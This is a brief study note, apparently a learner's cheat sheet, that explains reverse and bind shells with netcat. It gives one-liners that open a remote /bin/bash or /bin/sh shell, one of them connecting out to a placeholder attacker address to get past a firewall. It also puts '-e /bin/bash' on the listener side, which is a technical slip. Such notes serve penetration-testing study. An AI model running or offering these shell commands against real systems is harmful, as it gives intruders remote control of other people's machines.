#web #linux 

If we want to connect to another pc on the network, first we need to separate them into 2 pieces.

- Reverse shell
		We start a listener with the command `nc -lvnp <PORT> -e /bin/bash` and wait for the response. The target machine should execute `nc <LOCAL-IP> <PORT> -e /bin/bash` so it will connect to our machine, bypassing the firewall
- Bind shell
		We connect to the computer directly, but it requires down-settled firewall. We rather use it on linux, here is the command for it `mkfifo /tmp/f; nc -lvnp <PORT> < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f` 